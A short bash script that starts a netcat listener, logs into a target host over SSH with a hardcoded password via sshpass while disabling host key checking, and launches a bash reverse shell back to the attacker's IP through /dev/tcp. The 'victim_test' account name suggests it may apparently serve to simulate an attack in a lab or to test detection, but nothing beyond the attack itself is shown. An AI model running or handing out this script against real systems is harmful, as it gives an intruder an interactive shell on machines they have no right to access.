#!/bin/bash
VICTIM_IP=$1
ATTACKER_IP=$2
LPORT=4444

nc -lvnp $LPORT > /dev/null 2>&1 &
NC_PID=$!
sleep 2

sshpass -p 'Password123!' ssh \
    -o StrictHostKeyChecking=no \
    -o ConnectTimeout=10 \
    victim_test@$VICTIM_IP \
    "bash -c 'bash -i >& /dev/tcp/${ATTACKER_IP}/${LPORT} 0>&1 &' 2>/dev/null" \
    2>/dev/null || true

sleep 10
kill $NC_PID 2>/dev/null || true
exit 0
